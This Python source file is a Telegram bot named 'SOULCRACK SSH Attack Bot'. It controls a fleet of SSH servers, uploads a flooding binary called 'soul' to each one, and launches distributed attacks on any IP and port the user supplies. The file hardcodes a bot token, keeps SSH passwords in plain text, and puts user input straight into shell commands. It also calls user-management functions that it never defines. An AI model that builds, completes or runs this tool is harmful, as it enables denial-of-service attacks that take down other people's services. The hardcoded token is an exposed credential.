import os
import json
import asyncio
import time
import paramiko
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

BOT_TOKEN = "7150846110:AAGd8Dy-NxobgXHoqjYlW_DXMQFE28SIqWc"
OWNER_USER_ID = 6960427638

# Files
TOKENS_FILE = "tokens.json"
USERS_FILE = "users.json"
ATTACK_JOBS_FILE = "attack_jobs.json"
SERVERS_FILE = "servers.json"

def init_storage():
    if not os.path.exists(TOKENS_FILE):
        with open(TOKENS_FILE, 'w') as f:
            json.dump({"tokens": []}, f)
    
    if not os.path.exists(USERS_FILE):
        with open(USERS_FILE, 'w') as f:
            json.dump({"users": [OWNER_USER_ID]}, f)
    
    if not os.path.exists(ATTACK_JOBS_FILE):
        with open(ATTACK_JOBS_FILE, 'w') as f:
            json.dump({"jobs": {}}, f)
    
    if not os.path.exists(SERVERS_FILE):
        with open(SERVERS_FILE, 'w') as f:
            json.dump({"servers": []}, f)

def load_servers():
    with open(SERVERS_FILE, 'r') as f:
        return json.load(f)["servers"]

def save_servers(servers):
    with open(SERVERS_FILE, 'w') as f:
        json.dump({"servers": servers}, f)

def load_tokens():
    with open(TOKENS_FILE, 'r') as f:
        return json.load(f)["tokens"]

def save_tokens(tokens):
    with open(TOKENS_FILE, 'w') as f:
        json.dump({"tokens": tokens}, f)

def load_users():
    with open(USERS_FILE, 'r') as f:
        return json.load(f)["users"]

def save_users(users):
    with open(USERS_FILE, 'w') as f:
        json.dump({"users": users}, f)

def load_jobs():
    with open(ATTACK_JOBS_FILE, 'r') as f:
        return json.load(f)["jobs"]

def save_jobs(jobs):
    with open(ATTACK_JOBS_FILE, 'w') as f:
        json.dump({"jobs": jobs}, f)

def is_authorized(user_id):
    users = load_users()
    return user_id in users

# SSH Server Management
async def test_ssh_connection(hostname, username, password, port=22):
    """Test SSH connection to server"""
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(hostname, port, username, password, timeout=10)
        
        # Test basic command
        stdin, stdout, stderr = ssh.exec_command('uname -a')
        output = stdout.read().decode().strip()
        ssh.close()
        
        return True, f"✅ Connected successfully - {output}"
    except Exception as e:
        return False, f"❌ Connection failed: {str(e)}"

async def setup_server(hostname, username, password, port=22):
    """Setup attack tools on server"""
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(hostname, port, username, password, timeout=10)
        
        # Update and install dependencies
        commands = [
            'sudo apt-get update -y',
            'sudo apt-get install -y git curl wget python3 python3-pip',
            'sudo apt-get install -y screen htop',
            'echo "Setup completed successfully"'
        ]
        
        for cmd in commands:
            stdin, stdout, stderr = ssh.exec_command(cmd)
            # Wait for command to complete
            stdout.channel.recv_exit_status()
        
        ssh.close()
        return True, "✅ Server setup completed"
    except Exception as e:
        return False, f"❌ Setup failed: {str(e)}"

async def upload_binary_to_server(server, binary_content, filename="soul"):
    """Upload binary file to SSH server"""
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(server['hostname'], server.get('port', 22), 
                   server['username'], server['password'], timeout=10)
        
        # Upload binary using SFTP
        sftp = ssh.open_sftp()
        
        # Create temporary file locally
        temp_file = f"temp_{filename}"
        with open(temp_file, 'wb') as f:
            f.write(binary_content)
        
        # Upload to server
        sftp.put(temp_file, f"/tmp/{filename}")
        
        # Make executable
        ssh.exec_command(f"chmod +x /tmp/{filename}")
        
        # Clean up
        sftp.close()
        ssh.close()
        os.remove(temp_file)
        
        return True, "✅ Binary uploaded successfully"
    except Exception as e:
        return False, f"❌ Upload failed: {str(e)}"

async def run_attack_on_server(server, ip, port, attack_time, method="soul"):
    """Run attack command on a specific server"""
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(server['hostname'], server.get('port', 22), 
                   server['username'], server['password'], timeout=10)
        
        if method == "soul":
            cmd = f"sudo timeout {attack_time} /tmp/soul {ip} {port} {attack_time} || true"
        elif method == "stress":
            cmd = f"sudo timeout {attack_time} stress --cpu 4 --timeout {attack_time} || true"
        else:
            cmd = f"sudo timeout {attack_time} ping -c {attack_time} {ip} || true"
        
        # Run command in background using screen or nohup
        full_cmd = f"screen -dm bash -c '{cmd}'"
        stdin, stdout, stderr = ssh.exec_command(full_cmd)
        
        # Alternative: use nohup
        # full_cmd = f"nohup {cmd} > /dev/null 2>&1 &"
        # stdin, stdout, stderr = ssh.exec_command(full_cmd)
        
        # Get process ID
        stdin, stdout, stderr = ssh.exec_command(f"pgrep -f '{cmd}'")
        pid = stdout.read().decode().strip()
        
        ssh.close()
        
        return True, pid if pid else "unknown"
    except Exception as e:
        return False, str(e)

async def stop_attack_on_server(server):
    """Stop all attack processes on server"""
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(server['hostname'], server.get('port', 22), 
                   server['username'], server['password'], timeout=10)
        
        # Kill attack processes
        commands = [
            "sudo pkill -9 soul",
            "sudo pkill -9 stress",
            "sudo pkill -9 ping",
            "sudo pkill -9 timeout"
        ]
        
        for cmd in commands:
            ssh.exec_command(cmd)
        
        ssh.close()
        return True
    except Exception as e:
        print(f"Stop attack error on {server['hostname']}: {e}")
        return False

async def check_server_status(server):
    """Check if server is online and get basic info"""
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(server['hostname'], server.get('port', 22), 
                   server['username'], server['password'], timeout=10)
        
        # Get system info
        commands = {
            "Uptime": "uptime",
            "CPU": "lscpu | grep 'Model name' | cut -d: -f2 | xargs",
            "Memory": "free -h | grep Mem | awk '{print $2}'",
            "Load": "cat /proc/loadavg | awk '{print $1, $2, $3}'"
        }
        
        status_info = {}
        for key, cmd in commands.items():
            stdin, stdout, stderr = ssh.exec_command(cmd)
            output = stdout.read().decode().strip()
            status_info[key] = output if output else "N/A"
        
        ssh.close()
        return True, status_info
    except Exception as e:
        return False, str(e)

# Bot Commands for Server Management
async def add_server(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    if len(context.args) < 3:
        await update.message.reply_text(
            "❌ Usage: /addserver hostname username password [port=22]\n\n"
            "Example: /addserver 192.168.1.100 ubuntu mypassword 22"
        )
        return
    
    hostname = context.args[0]
    username = context.args[1]
    password = context.args[2]
    port = int(context.args[3]) if len(context.args) > 3 else 22
    
    await update.message.reply_text("🔄 Testing SSH connection...")
    
    success, message = await test_ssh_connection(hostname, username, password, port)
    
    if success:
        servers = load_servers()
        
        # Check if server already exists
        for server in servers:
            if server['hostname'] == hostname:
                await update.message.reply_text("⚠️ Server already exists!")
                return
        
        new_server = {
            'hostname': hostname,
            'username': username,
            'password': password,
            'port': port,
            'status': 'connected',
            'added_time': time.time()
        }
        
        servers.append(new_server)
        save_servers(servers)
        
        await update.message.reply_text(
            f"✅ Server added successfully!\n\n"
            f"🖥️ Hostname: {hostname}\n"
            f"👤 Username: {username}\n"
            f"🔌 Port: {port}\n\n"
            f"📊 Total servers: {len(servers)}"
        )
        
        # Auto-setup server
        await update.message.reply_text("🔄 Setting up server...")
        setup_success, setup_msg = await setup_server(hostname, username, password, port)
        await update.message.reply_text(setup_msg)
    else:
        await update.message.reply_text(f"❌ Failed to add server: {message}")

async def list_servers(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    servers = load_servers()
    
    if not servers:
        await update.message.reply_text("❌ No servers added yet!")
        return
    
    message = f"🖥️ Available Servers ({len(servers)}):\n\n"
    
    for i, server in enumerate(servers, 1):
        # Test connection
        success, _ = await test_ssh_connection(
            server['hostname'], 
            server['username'], 
            server['password'], 
            server.get('port', 22)
        )
        
        status = "🟢 Online" if success else "🔴 Offline"
        message += f"{i}. {server['hostname']} - {server['username']} - {status}\n"
    
    await update.message.reply_text(message)

async def remove_server(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    if not context.args:
        await update.message.reply_text("❌ Usage: /removeserver HOSTNAME")
        return
    
    hostname = context.args[0]
    servers = load_servers()
    
    found = False
    updated_servers = []
    
    for server in servers:
        if server['hostname'] == hostname:
            found = True
        else:
            updated_servers.append(server)
    
    if found:
        save_servers(updated_servers)
        await update.message.reply_text(f"✅ Server {hostname} removed successfully!")
    else:
        await update.message.reply_text("❌ Server not found!")

async def test_all_servers(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    servers = load_servers()
    
    if not servers:
        await update.message.reply_text("❌ No servers added yet!")
        return
    
    await update.message.reply_text("🔄 Testing all servers...")
    
    online_count = 0
    message = "📊 Server Status:\n\n"
    
    for server in servers:
        success, status_msg = await test_ssh_connection(
            server['hostname'], 
            server['username'], 
            server['password'], 
            server.get('port', 22)
        )
        
        status = "🟢 Online" if success else "🔴 Offline"
        online_count += 1 if success else 0
        message += f"🖥️ {server['hostname']} - {status}\n"
        if not success:
            message += f"   💬 {status_msg}\n"
    
    message += f"\n📈 Summary: {online_count}/{len(servers)} servers online"
    
    await update.message.reply_text(message)

async def server_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    servers = load_servers()
    
    if not servers:
        await update.message.reply_text("❌ No servers added yet!")
        return
    
    await update.message.reply_text("🔄 Checking server status...")
    
    message = "📊 Detailed Server Status:\n\n"
    
    for i, server in enumerate(servers, 1):
        success, info = await check_server_status(server)
        
        if success:
            message += f"🖥️ Server {i}: {server['hostname']}\n"
            message += f"   🟢 Status: Online\n"
            message += f"   ⏰ Uptime: {info.get('Uptime', 'N/A')}\n"
            message += f"   🧠 CPU: {info.get('CPU', 'N/A')}\n"
            message += f"   💾 Memory: {info.get('Memory', 'N/A')}\n"
            message += f"   📊 Load: {info.get('Load', 'N/A')}\n\n"
        else:
            message += f"🖥️ Server {i}: {server['hostname']}\n"
            message += f"   🔴 Status: Offline\n"
            message += f"   💬 Error: {info}\n\n"
    
    await update.message.reply_text(message)

# Enhanced Attack Function for SSH Servers
async def start_attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    if len(context.args) != 3:
        await update.message.reply_text("❌ Usage: /attack IP PORT TIME")
        return
    
    ip, port, attack_time = context.args
    
    # Get SSH servers
    servers = load_servers()
    
    if not servers:
        await update.message.reply_text("❌ No SSH servers added! Use /addserver first.")
        return
    
    await update.message.reply_text("🔄 Starting distributed attack via SSH servers...")
    
    success_count = 0
    failed_count = 0
    job_id = str(int(time.time()))
    jobs = load_jobs()
    
    jobs[job_id] = {
        'ip': ip,
        'port': port,
        'time': attack_time,
        'start_time': time.time(),
        'servers_used': [],
        'status': 'running',
        'type': 'ssh'
    }
    
    # Launch attacks on all servers
    await update.message.reply_text(f"🎯 Launching attacks on {len(servers)} servers...")
    
    for server in servers:
        try:
            success, pid = await run_attack_on_server(server, ip, port, attack_time)
            
            if success:
                success_count += 1
                jobs[job_id]['servers_used'].append({
                    'hostname': server['hostname'],
                    'pid': pid,
                    'status': 'running'
                })
                print(f"✅ Attack started on {server['hostname']} (PID: {pid})")
            else:
                failed_count += 1
                print(f"❌ Attack failed on {server['hostname']}: {pid}")
                
        except Exception as e:
            failed_count += 1
            print(f"Attack error on {server['hostname']}: {e}")
    
    jobs[job_id]['success_count'] = success_count
    save_jobs(jobs)
    
    await update.message.reply_text(
        f"🎯 SSH ATTACK LAUNCHED!\n\n"
        f"🎯 Target: {ip}:{port}\n"
        f"⏰ Time: {attack_time}s\n"
        f"🖥️ Total Servers: {len(servers)}\n"
        f"✅ Successful: {success_count}\n"
        f"❌ Failed: {failed_count}\n"
        f"📊 Job ID: {job_id}"
    )
    
    # Monitor completion
    if success_count > 0:
        asyncio.create_task(monitor_ssh_job_completion(job_id, update.message.chat_id, int(attack_time)))

# Enhanced Stop Function for SSH
async def stop_attacks(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    await update.message.reply_text("🛑 Stopping all attacks on SSH servers...")
    
    # Stop SSH Servers
    servers = load_servers()
    server_stopped = 0
    
    for server in servers:
        if await stop_attack_on_server(server):
            server_stopped += 1
    
    # Update jobs
    jobs = load_jobs()
    stopped_jobs = 0
    for job_id, job_info in jobs.items():
        if job_info.get('status') == 'running' and job_info.get('type') == 'ssh':
            jobs[job_id]['status'] = 'stopped'
            stopped_jobs += 1
    
    save_jobs(jobs)
    
    await update.message.reply_text(
        f"✅ ALL SSH ATTACKS STOPPED!\n\n"
        f"🖥️ Stopped SSH Servers: {server_stopped}\n"
        f"📊 Stopped Jobs: {stopped_jobs}\n\n"
        f"🚀 Ready for new attacks!"
    )

# Enhanced Binary Upload for SSH
async def add_binary(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    servers = load_servers()
    if not servers:
        await update.message.reply_text("❌ No SSH servers added! Use /addserver first.")
        return
    
    await update.message.reply_text("📤 Please send the binary file...")

async def handle_binary(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    if not update.message.document:
        await update.message.reply_text("❌ Please send a file!")
        return
    
    file = await update.message.document.get_file()
    file_path = f"temp_{update.message.document.file_name}"
    await file.download_to_drive(file_path)
    
    with open(file_path, 'rb') as f:
        binary_content = f.read()
    
    os.remove(file_path)
    
    servers = load_servers()
    success_count = 0
    failed_count = 0
    
    await update.message.reply_text(f"🔄 Uploading binary to {len(servers)} servers...")
    
    for server in servers:
        success, message = await upload_binary_to_server(server, binary_content)
        if success:
            success_count += 1
        else:
            failed_count += 1
    
    await update.message.reply_text(
        f"✅ Upload completed!\n"
        f"🖥️ Success: {success_count}\n"
        f"❌ Failed: {failed_count}"
    )

# Enhanced Status Function
async def check_status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    servers = load_servers()
    jobs = load_jobs()
    
    active_jobs = 0
    for job_id, job_info in jobs.items():
        if job_info.get('status') == 'running' and job_info.get('type') == 'ssh':
            active_jobs += 1
    
    # Test server connectivity
    online_servers = 0
    for server in servers:
        success, _ = await test_ssh_connection(
            server['hostname'], 
            server['username'], 
            server['password'], 
            server.get('port', 22)
        )
        if success:
            online_servers += 1
    
    status_message = f"📊 SSH ATTACK STATUS:\n\n"
    status_message += f"🖥️ Total Servers: {len(servers)}\n"
    status_message += f"🟢 Online Servers: {online_servers}\n"
    status_message += f"🔥 Active Jobs: {active_jobs}\n\n"
    
    if active_jobs > 0:
        status_message += "🎯 SSH Attacks are running...\n"
    else:
        status_message += "💤 No active SSH attacks\n"
    
    await update.message.reply_text(status_message)

# Enhanced Start Command
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    await update.message.reply_text(
        "🤖 Welcome to SOULCRACK SSH Attack Bot!\n\n"
        "🖥️ SSH Server Commands:\n"
        "/addserver - Add SSH server\n"
        "/listservers - List all servers\n"
        "/removeserver - Remove server\n"
        "/testservers - Test all servers\n"
        "/serverstatus - Detailed server status\n\n"
        "⚡ Attack Commands:\n"
        "/attack ip port time - Start SSH attack\n"
        "/addbinary - Upload binary to servers\n"
        "/status - Check attack status\n"
        "/stop - Stop all attacks\n\n"
        "👥 User Management:\n"
        "/add user_id - Add user\n"
        "/remove user_id - Remove user\n"
        "/users - List authorized users"
    )

# Monitor SSH Job Completion
async def monitor_ssh_job_completion(job_id, chat_id, attack_time):
    app = Application.builder().token(BOT_TOKEN).build()
    
    # Wait for attack duration + buffer
    await asyncio.sleep(attack_time + 10)
    
    jobs = load_jobs()
    if job_id not in jobs:
        return
    
    if jobs[job_id].get('status') == 'stopped':
        return
    
    # Mark as completed
    job_info = jobs[job_id]
    jobs[job_id]['status'] = 'completed'
    save_jobs(jobs)
    
    await app.bot.send_message(
        chat_id=chat_id,
        text=f"✅ SSH ATTACK COMPLETED!\n\n"
             f"🎯 Job ID: {job_id}\n"
             f"🎯 Target: {job_info['ip']}:{job_info['port']}\n"
             f"⏰ Time: {job_info['time']}s\n"
             f"🖥️ Servers Used: {job_info['success_count']}\n\n"
             f"🚀 Ready for new attacks!"
    )

def main():
    init_storage()
    
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Basic commands
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("add", add_user))
    application.add_handler(CommandHandler("remove", remove_user))
    application.add_handler(CommandHandler("users", list_users))
    
    # SSH Server commands
    application.add_handler(CommandHandler("addserver", add_server))
    application.add_handler(CommandHandler("listservers", list_servers))
    application.add_handler(CommandHandler("removeserver", remove_server))
    application.add_handler(CommandHandler("testservers", test_all_servers))
    application.add_handler(CommandHandler("serverstatus", server_status))
    
    # Attack commands
    application.add_handler(CommandHandler("addbinary", add_binary))
    application.add_handler(CommandHandler("attack", start_attack))
    application.add_handler(CommandHandler("status", check_status))
    application.add_handler(CommandHandler("stop", stop_attacks))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_binary))
    
    print("🤖 SOULCRACK SSH Bot is running...")
    print(f"👑 Owner ID: {OWNER_USER_ID}")
    
    # Load existing servers and show status
    servers = load_servers()
    print(f"🖥️ Loaded {len(servers)} SSH servers")
    
    application.run_polling()

if __name__ == "__main__":
    # Install required package
    try:
        import paramiko
    except ImportError:
        print("❌ paramiko not installed. Installing...")
        os.system("pip install paramiko")
        import paramiko
    
    main()